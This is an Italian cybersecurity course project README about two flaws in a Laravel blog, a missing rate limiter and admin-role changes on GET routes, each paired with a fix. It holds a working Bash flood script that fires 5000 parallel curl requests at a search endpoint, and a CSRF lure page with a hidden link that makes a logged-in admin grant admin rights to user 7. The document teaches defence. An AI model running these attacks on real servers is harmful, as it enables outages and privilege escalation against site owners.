# PROGETTO CYBERSECURITY *Antonio Napoletano*

## CHALLENGE 1: Rate limiter mancante

In assenza di un meccanismo che blocchi tentativi consecutivi di accesso a determinate risorse ci si espone al pericolo di attacchi brute force o DoS.


![DoS SH Script](images/dos_script.png)

### Script di Simulazione DoS (Denial of Service)

Questo script Bash esegue una simulazione di attacco **DoS (Denial of Service)** contro un endpoint di ricerca HTTP, a scopo **didattico e di test**.  
Utilizza `curl` per inviare migliaia di richieste GET in parallelo verso l’API, consentendo di valutare la **resistenza del backend** a un traffico eccessivo.

> ⚠️ **Attenzione**: questo script è destinato esclusivamente a test locali, in ambienti controllati.  
> ⚠️ L’utilizzo su server non autorizzati è **vietato** e può essere **perseguibile legalmente**.

---

### Endpoint di destinazione

```http://cyber.blog:8000/articles/search?query=```

---

### Funzionamento

- Invia **5000 richieste GET** all’endpoint, tutte con lo stesso parametro di query: `query=hacked`
- Le richieste sono inviate **in parallelo** (background) per aumentare la pressione sul server
- L’output delle richieste viene scartato (`> /dev/null`) per massimizzare le prestazioni
- Lo script utilizza `wait` per attendere il completamento di tutte le richieste prima di stampare il messaggio finale

---

![DoS SH Script](images/dos_eseguito.png)

![DoS SH Script](images/dos_eseguito2.png)

## ⚠️ **Attenzione**
- Se il middleware non è thread-safe, potrebbe non gestire correttamente 5000 richieste simultanee.
- Se si usa `curl` in parallelo (`&`), potresti saturare il server prima che il rate limit riesca a bloccare.

Stiamo lanciando 5000 processi in background, quasi istantaneamente, che inviano richieste HTTP simultanee.

Molti middleware di rate limiting (come Laravel throttle) non sono progettati per gestire attacchi DoS reali, soprattutto:

- Se non c'è una cache persistente (come Redis)

- Se le richieste vengono gestite in parallelo anziché in sequenza

- Se il middleware è applicato a livello di route, e non a livello di proxy/reverse proxy (come Nginx o un WAF)

```sh
#!/bin/bash

URL="http://cyber.blog:8000/articles/search?query="
WORD="hacked"
COUNT=5000
BATCH=20

for ((i=1; i<=COUNT; i++)); do
    curl -s "${URL}${WORD}" > /dev/null &
    
    # Ogni BATCH richieste, attendi che finiscano
    if (( i % BATCH == 0 )); then
        wait
    fi
done

wait
echo "Simulazione DoS completata: $COUNT richieste inviate."
```
*Una versione dello script che invia richieste più lentamente o in piccoli gruppi.*

## Mitigazione

- Prevedere una protezione globale e/o protezioni specifiche per funzionalità pubbliche facilmente accessibili esternamente.
- Verificare se è già presente un meccanismo di **rate limiting** per il sistema di autenticazione utilizzato (es. Fortify) e, in caso affermativo, adattarlo alle proprie esigenze.
- Creare un **Rate limiter** specifico per l’endpoint `/article/search`, in quanto è un’operazione pubblica.
- Valutare se sia necessario implementare un **Rate limiter globale**.
- Includere un blocco temporaneo per indirizzi IP che superano le soglie di accesso consentite.

## Protezione globale e/o per funzionalità pubbliche

Laravel usa i middleware per gestire il traffico. Per proteggere tutte le rotte pubbliche (come la ricerca `/articles/search`), possiamo applicare throttle middleware personalizzati.

```php
Route::middleware(['throttle:search'])->get('/articles/search', [ArticleController::class, 'search'])->name('articles.search');
```

Questa istruzione definisce una **route HTTP GET** per l’endpoint `/articles/search`.

- `Route::middleware(['throttle:search'])`: applica un **middleware di tipo throttle** con la configurazione chiamata `search`.  
  Questo middleware serve a **limitare il numero di richieste** che un client può fare a questo endpoint in un determinato intervallo di tempo, proteggendo così il sistema da sovraccarichi o attacchi di tipo DoS (Denial of Service).

- `get('/articles/search', [ArticleController::class, 'search'])`: specifica che per le richieste GET verso `/articles/search` deve essere chiamato il metodo `search` della classe `ArticleController`.

In sintesi, questa route consente di eseguire ricerche di articoli limitando il numero di richieste per utente/IP secondo la regola di throttling definita come `search`.

## Configurazione del Rate Limiter con Laravel Fortify

Se si usa **Laravel Fortify** per l’autenticazione, Fortify include già un **rate limiter** per login, registrazione, 2FA, ecc.

### Come e dove configurarlo

Apriamo il file:

`app/Providers/FortifyServiceProvider.php`

Aggiungiamo nel metodo `boot()`

```php
RateLimiter::for('search', function (Request $request) {
    return Limit::perMinute(10)->by($request->ip());
});
```

### Capire se serve un rate limiter globale

Possiamo aggiungere un rate limiter globale a tutte le rotte pubbliche.

Nel file: `bootstrap/app.php` all'interno di:

```php
->withMiddleware(function (Middleware $middleware) {
    $middleware->alias([
        'admin' => App\Http\Middleware\UserIsAdmin::class,
        'revisor' => App\Http\Middleware\UserIsRevisor::class,
        'writer' => App\Http\Middleware\UserIsWriter::class,
        'admin.local'=> App\Http\Middleware\OnlyLocalAdmin::class
    ]);
})
```

Aggiungiamo:

```php
->withMiddleware(function (Middleware $middleware) {
    $middleware->append(RateLimit::class); // <- Rate Limiter
    $middleware->alias([
        'admin' => App\Http\Middleware\UserIsAdmin::class,
        'revisor' => App\Http\Middleware\UserIsRevisor::class,
        'writer' => App\Http\Middleware\UserIsWriter::class,
        'admin.local'=> App\Http\Middleware\OnlyLocalAdmin::class
    ]);
})
```

Adesso la rotta `/articles/search` potrà ritornare ad essere:

```php
Route::get('/articles/search', [ArticleController::class, 'search'])->name('articles.search');
```

### Come funziona nel global middleware RateLimit

Ogni richiesta passa prima dal middleware RateLimit.

Il middleware conta e limita le richieste in base all’IP.

Se superi la soglia, riceverai errore 429.

Altrimenti la richiesta continua normalmente.

### Blocco IP Temporaneo

```php
class RateLimit
{
    protected $maxAttempts = 10;        // Numero massimo di richieste consentite nel periodo
    protected $decaySeconds = 60;       // Durata della finestra in secondi (60 secondi)
    protected $blockDuration = 300;     // Durata del blocco IP in secondi (300 secondi = 5 minuti)

    public function handle(Request $request, Closure $next)
    {
        // Genera una chiave univoca per il client (qui basata sull'IP)
        $key = $this->resolveRequestSignature($request);

        // Chiavi per il contatore delle richieste e il blocco IP
        $blockedKey = "blocked_ip:{$key}";
        $attemptsKey = "ip_attempts:{$key}";

        // Se l'IP è bloccato, abortiamo subito con 429
        if (Cache::has($blockedKey)) {
            Log::info("IP bloccato: " . $request->ip());
            abort(429);
        }

        // Recupera il numero attuale di tentativi
        $attempts = Cache::get($attemptsKey, 0);

        // Se è il primo tentativo, metti il contatore con scadenza
        if ($attempts == 0) {
            Cache::put($attemptsKey, 1, $this->decaySeconds);  // Imposta il contatore con scadenza di $this->decaySeconds
        } else {
            // Incrementa i tentativi e prolungane la scadenza
            Cache::increment($attemptsKey);  
            Cache::put($attemptsKey, $attempts + 1, $this->decaySeconds); // Rinnova la scadenza
        }

        // Se il numero di tentativi supera il limite, blocca l'IP per il periodo specificato
        if ($attempts + 1 > $this->maxAttempts) {
            Cache::put($blockedKey, true, $this->blockDuration); // Blocca l'IP
            Log::warning("Blocco IP attivato per l'IP: " . $request->ip());
            abort(429);
        }

        return $next($request);
    }

    /**
     * Genera una chiave univoca per la richiesta (basata sull'IP).
     */
    protected function resolveRequestSignature(Request $request): string
    {
        return sha1($request->ip());
    }
}
```
### Risultato:

![DoS Result](images/result.png)

## CHALLENGE 2: Operazioni critiche in get

Alcune funzionalità critiche potrebbero essere state implementate con rotte get
facilitando molto i giochi di un hacker in quanto si bypassa la protezione csrf.
Ci si espone a possibili attacchi *CSRF* portando in questo caso ad una **vertical
escalation of privileges**.

La procedura prevede di modificare lo script in `index.html` per impostare l'ID dell'utente target, quindi inviare la pagina alla vittima, che deve essere loggata e avere permessi di amministratore. 
Quando la vittima clicca su un bottone, verrà reindirizzata a una pagina di *distrazione*.

![Sus Page](images/sus_page1.png)
![Sus Page](images/sus_page2.png)
*Pagina di distrazione*

Dopo 5 secondi, un click su un bottone nascosto invia una richiesta per elevare l'utente ai privilegi di amministratore.

```php
<a id="csrf-link" href="http://internal.admin:8000/admin/7/set-admin" class="button" style="display: none;">Adopt a cute bear for free!</a>
```

## Mitigazione
- Cambiare le rotte incriminate da get a patch, eliminando il link nella vista rimpiazzandoli con un form. 
- Se non si è in Laravel assicurarsi che sia implementato e funzionante un meccanismo di protezione da csrf attack.

```php
Route::patch('/admin/{user}/set-admin', [AdminController::class, 'setAdmin'])->name('admin.setAdmin');
Route::patch('/admin/{user}/set-revisor', [AdminController::class, 'setRevisor'])->name('admin.setRevisor');
Route::patch('/admin/{user}/set-writer', [AdminController::class, 'setWriter'])->name('admin.setWriter');
```

Nel file `index.html`:

```html
<td>
    @switch($role)
        @case('admin')
            <form action="{{route('admin.setAdmin', $user)}}" method="POST">
                @csrf
                @method('PATCH')
                <button type="submit" class="btn btn-secondary">Enable {{$role}}</button>
            </form> 
            @break
        @case('revisor')
            <form action="{{route('admin.setRevisor', $user)}}" method="POST">
                @csrf
                @method('PATCH')
                <button type="submit" class="btn btn-secondary">Enable {{$role}}</button>
            </form> 
            @break
        @case('writer')
            <form action="{{route('admin.setWriter', $user)}}" method="POST">
                @csrf
                @method('PATCH')
                <button type="submit" class="btn btn-secondary">Enable {{$role}}</button>
            </form> 
        @break
    @endswitch
</td>
```